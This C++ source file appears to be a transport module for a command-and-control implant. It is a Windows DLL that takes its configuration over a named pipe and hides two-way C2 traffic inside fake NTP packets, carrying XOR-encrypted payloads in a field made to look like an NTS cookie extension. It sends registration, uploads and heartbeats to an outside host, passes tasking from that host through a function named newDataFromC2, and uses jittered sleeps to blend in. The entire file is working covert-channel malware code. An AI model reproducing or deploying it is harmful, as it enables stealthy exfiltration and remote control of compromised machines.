#include <winsock2.h>
#include <ws2tcpip.h>
#include "../common/CommunicationNamedPipes.h"

#include <cstdint>
#include <cstring>
#include <cstdlib>
#include <ctime>
#include <thread>
#include <vector>

#pragma comment(lib, "ws2_32.lib")

namespace {
using Bytes = std::vector<byte>;

static constexpr int NTP_HEADER_SIZE = 48;
static constexpr uint16_t EXT_TYPE_NTS_COOKIE = 0x0304;
static constexpr uint32_t NTP_EPOCH_OFFSET = 2208988800UL;
static constexpr int SESSION_TOKEN_LEN = 4;

static constexpr uint8_t MSG_REGISTER  = 0x00;
static constexpr uint8_t MSG_DATA_UP   = 0x01;
static constexpr uint8_t MSG_DATA_DOWN = 0x02;
static constexpr uint8_t MSG_HEARTBEAT = 0x03;
static constexpr uint8_t MSG_ACK       = 0x04;

struct NtpConfig {
    std::string host;
    int port = 8123;
    Bytes psk;
    int sleepMs = 5000;
    int sleepRandomMs = 5000;
};

class Winsock {
public:
    Winsock() {
        WSADATA data = {};
        started_ = WSAStartup(MAKEWORD(2, 2), &data) == 0;
    }
    ~Winsock() { if (started_) WSACleanup(); }
    bool ready() const { return started_; }
    Winsock(const Winsock&) = delete;
    Winsock& operator=(const Winsock&) = delete;
private:
    bool started_ = false;
};

void sha256_simple(const uint8_t* data, size_t len, uint8_t out[32]) {
    uint32_t h[8] = {
        0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a,
        0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19
    };
    static const uint32_t k[64] = {
        0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
        0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
        0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
        0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
        0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
        0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
        0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
        0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
    };
    size_t padded_len = ((len + 8) / 64 + 1) * 64;
    std::vector<uint8_t> msg(padded_len, 0);
    memcpy(msg.data(), data, len);
    msg[len] = 0x80;
    uint64_t bitlen = (uint64_t)len * 8;
    for (int i = 0; i < 8; i++)
        msg[padded_len - 1 - i] = (uint8_t)(bitlen >> (i * 8));
    for (size_t off = 0; off < padded_len; off += 64) {
        uint32_t w[64];
        for (int i = 0; i < 16; i++)
            w[i] = ((uint32_t)msg[off+i*4]<<24)|((uint32_t)msg[off+i*4+1]<<16)|
                    ((uint32_t)msg[off+i*4+2]<<8)|msg[off+i*4+3];
        for (int i = 16; i < 64; i++) {
            uint32_t s0 = ((w[i-15]>>7)|(w[i-15]<<25))^((w[i-15]>>18)|(w[i-15]<<14))^(w[i-15]>>3);
            uint32_t s1 = ((w[i-2]>>17)|(w[i-2]<<15))^((w[i-2]>>19)|(w[i-2]<<13))^(w[i-2]>>10);
            w[i] = w[i-16] + s0 + w[i-7] + s1;
        }
        uint32_t a=h[0],b=h[1],c=h[2],d=h[3],e=h[4],f=h[5],g=h[6],hh=h[7];
        for (int i = 0; i < 64; i++) {
            uint32_t S1=((e>>6)|(e<<26))^((e>>11)|(e<<21))^((e>>25)|(e<<7));
            uint32_t ch=(e&f)^((~e)&g);
            uint32_t temp1=hh+S1+ch+k[i]+w[i];
            uint32_t S0=((a>>2)|(a<<30))^((a>>13)|(a<<19))^((a>>22)|(a<<10));
            uint32_t maj=(a&b)^(a&c)^(b&c);
            uint32_t temp2=S0+maj;
            hh=g;g=f;f=e;e=d+temp1;d=c;c=b;b=a;a=temp1+temp2;
        }
        h[0]+=a;h[1]+=b;h[2]+=c;h[3]+=d;h[4]+=e;h[5]+=f;h[6]+=g;h[7]+=hh;
    }
    for (int i = 0; i < 8; i++) {
        out[i*4]=(h[i]>>24)&0xff; out[i*4+1]=(h[i]>>16)&0xff;
        out[i*4+2]=(h[i]>>8)&0xff; out[i*4+3]=h[i]&0xff;
    }
}

void derive_key(const Bytes& psk, uint32_t token, uint8_t key[32]) {
    Bytes input(psk.size() + 4);
    memcpy(input.data(), psk.data(), psk.size());
    input[psk.size()] = token & 0xff;
    input[psk.size()+1] = (token>>8) & 0xff;
    input[psk.size()+2] = (token>>16) & 0xff;
    input[psk.size()+3] = (token>>24) & 0xff;
    sha256_simple(input.data(), input.size(), key);
}

void xor_crypt(uint8_t* data, size_t len, const uint8_t key[32]) {
    for (size_t i = 0; i < len; i++) data[i] ^= key[i % 32];
}

uint64_t current_ntp_timestamp() {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER uli;
    uli.LowPart = ft.dwLowDateTime;
    uli.HighPart = ft.dwHighDateTime;
    // FILETIME is 100ns intervals since 1601-01-01
    // NTP epoch is 1900-01-01, Unix epoch is 1970-01-01
    // Offset from 1601 to 1900: 9435484800 seconds = 94354848000000000 100ns
    uint64_t epoch1900 = uli.QuadPart - 94354848000000000ULL;
    uint64_t sec = epoch1900 / 10000000ULL;
    uint64_t frac = (uint64_t)((double)(epoch1900 % 10000000ULL) / 10000000.0 * 4294967296.0);
    return (sec << 32) | (frac & 0xFFFFFFFFULL);
}

void build_ntp_client_header(uint8_t buf[NTP_HEADER_SIZE]) {
    memset(buf, 0, NTP_HEADER_SIZE);
    buf[0] = (0 << 6) | (4 << 3) | 3;
    buf[2] = 6;
    buf[3] = (uint8_t)(-20);
    uint64_t ts = current_ntp_timestamp();
    for (int i = 0; i < 8; i++) buf[40 + i] = (ts >> (56 - i * 8)) & 0xff;
}

Bytes build_extension(uint32_t token, uint8_t type, const Bytes& payload, const Bytes& psk) {
    Bytes encrypted = payload;
    uint8_t key[32];
    derive_key(psk, token, key);
    xor_crypt(encrypted.data(), encrypted.size(), key);

    int content_len = SESSION_TOKEN_LEN + 1 + (int)encrypted.size();
    int padded = (content_len + 4 + 3) & ~3;
    if (padded < 28) padded = 28;

    Bytes ext(padded, 0);
    ext[0] = (EXT_TYPE_NTS_COOKIE >> 8) & 0xff;
    ext[1] = EXT_TYPE_NTS_COOKIE & 0xff;
    ext[2] = (padded >> 8) & 0xff;
    ext[3] = padded & 0xff;
    ext[4] = token & 0xff;
    ext[5] = (token >> 8) & 0xff;
    ext[6] = (token >> 16) & 0xff;
    ext[7] = (token >> 24) & 0xff;
    ext[8] = type;
    if (!encrypted.empty()) memcpy(&ext[9], encrypted.data(), encrypted.size());
    return ext;
}

bool parse_response(const uint8_t* data, int len, uint32_t token, const Bytes& psk,
                    uint8_t& type_out, Bytes& payload_out) {
    if (len < NTP_HEADER_SIZE + 4) return false;
    const uint8_t* ext = data + NTP_HEADER_SIZE;
    int ext_len = len - NTP_HEADER_SIZE;
    if (ext_len < 9) return false;
    uint16_t etype = ((uint16_t)ext[0] << 8) | ext[1];
    uint16_t flen = ((uint16_t)ext[2] << 8) | ext[3];
    if (etype != EXT_TYPE_NTS_COOKIE || flen < 9 || flen > ext_len) return false;
    type_out = ext[8];
    int plen = flen - 9;
    if (plen < 0) plen = 0;
    payload_out.resize(plen);
    if (plen > 0) memcpy(payload_out.data(), &ext[9], plen);
    uint8_t key[32];
    derive_key(psk, token, key);
    xor_crypt(payload_out.data(), payload_out.size(), key);
    return true;
}

NtpConfig parse_config(const Bytes& cfg) {
    NtpConfig config;
    const char* marker = "NTPCFG\0\0";
    size_t pos = 0;
    bool found = false;
    for (size_t i = 0; i + 8 <= cfg.size(); i++) {
        if (memcmp(&cfg[i], marker, 8) == 0) { pos = i + 8; found = true; break; }
    }
    if (!found) return config;
    if (pos + 5 > cfg.size()) return config;
    pos++; // skip parent type
    uint32_t plen = cfg[pos]|(cfg[pos+1]<<8)|(cfg[pos+2]<<16)|(cfg[pos+3]<<24);
    pos += 4;
    size_t end = pos + plen;
    if (end > cfg.size()) end = cfg.size();
    while (pos + 5 <= end) {
        uint8_t t = cfg[pos++];
        uint32_t l = cfg[pos]|(cfg[pos+1]<<8)|(cfg[pos+2]<<16)|(cfg[pos+3]<<24);
        pos += 4;
        if (pos + l > end) break;
        switch (t) {
            case 0x01: config.host = std::string((const char*)&cfg[pos], l); break;
            case 0x02: if (l==4) config.port = cfg[pos]|(cfg[pos+1]<<8)|(cfg[pos+2]<<16)|(cfg[pos+3]<<24); break;
            case 0x03: config.psk.assign(&cfg[pos], &cfg[pos]+l); break;
            case 0x04: if (l==4) config.sleepMs = cfg[pos]|(cfg[pos+1]<<8)|(cfg[pos+2]<<16)|(cfg[pos+3]<<24); break;
            case 0x05: if (l==4) config.sleepRandomMs = cfg[pos]|(cfg[pos+1]<<8)|(cfg[pos+2]<<16)|(cfg[pos+3]<<24); break;
        }
        pos += l;
    }
    return config;
}

void serve_ntp(CommunicationNamedPipes& pipe, const NtpConfig& config) {
    SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) return;

    sockaddr_in server = {};
    server.sin_family = AF_INET;
    server.sin_port = htons((u_short)config.port);
    inet_pton(AF_INET, config.host.c_str(), &server.sin_addr);

    DWORD timeout = 10000;
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (const char*)&timeout, sizeof(timeout));

    srand((unsigned)time(NULL) ^ GetCurrentProcessId());
    uint32_t session_token = (uint32_t)rand();
    bool registered = false;

    while (pipe.isConnected()) {
        Bytes metadata = pipe.getMetadata();
        if (!pipe.isConnected() || metadata.empty()) break;

        Bytes data_to_send = pipe.getDataToSend();

        Bytes payload;
        uint8_t msg_type;

        if (!registered) {
            msg_type = MSG_REGISTER;
            payload = metadata;
        } else if (!data_to_send.empty()) {
            msg_type = MSG_DATA_UP;
            uint32_t mlen = (uint32_t)metadata.size();
            payload.resize(4 + metadata.size() + data_to_send.size());
            payload[0] = mlen & 0xff;
            payload[1] = (mlen>>8) & 0xff;
            payload[2] = (mlen>>16) & 0xff;
            payload[3] = (mlen>>24) & 0xff;
            memcpy(&payload[4], metadata.data(), metadata.size());
            memcpy(&payload[4+metadata.size()], data_to_send.data(), data_to_send.size());
        } else {
            msg_type = MSG_HEARTBEAT;
        }

        Bytes ext = build_extension(session_token, msg_type, payload, config.psk);

        uint8_t ntp_header[NTP_HEADER_SIZE];
        build_ntp_client_header(ntp_header);

        Bytes packet(NTP_HEADER_SIZE + ext.size());
        memcpy(packet.data(), ntp_header, NTP_HEADER_SIZE);
        memcpy(packet.data() + NTP_HEADER_SIZE, ext.data(), ext.size());

        sendto(sock, (const char*)packet.data(), (int)packet.size(), 0,
               (sockaddr*)&server, sizeof(server));

        uint8_t recv_buf[2048];
        sockaddr_in from = {};
        int from_len = sizeof(from);
        int received = recvfrom(sock, (char*)recv_buf, sizeof(recv_buf), 0,
                                (sockaddr*)&from, &from_len);

        if (received > NTP_HEADER_SIZE) {
            uint8_t rtype;
            Bytes rpayload;
            if (parse_response(recv_buf, received, session_token, config.psk, rtype, rpayload)) {
                if (rtype == MSG_ACK) {
                    if (!registered) registered = true;
                } else if (rtype == MSG_DATA_DOWN && !rpayload.empty()) {
                    if (!registered) registered = true;
                    pipe.newDataFromC2(rpayload);
                }
            }
        }

        int sleep_ms = config.sleepMs;
        if (config.sleepRandomMs > 0) sleep_ms += rand() % config.sleepRandomMs;
        Sleep(sleep_ms);
    }

    closesocket(sock);
}

} // namespace

extern "C" __declspec(dllexport) void __cdecl start(const char* pipeName) {
    if (!pipeName || !*pipeName) return;
    Winsock winsock;
    if (!winsock.ready()) return;
    CommunicationNamedPipes pipe(pipeName, {});
    const Bytes configuration = pipe.connect();
    if (!pipe.isConnected()) return;
    NtpConfig config = parse_config(configuration);
    if (config.host.empty() || config.psk.empty()) return;
    serve_ntp(pipe, config);
}
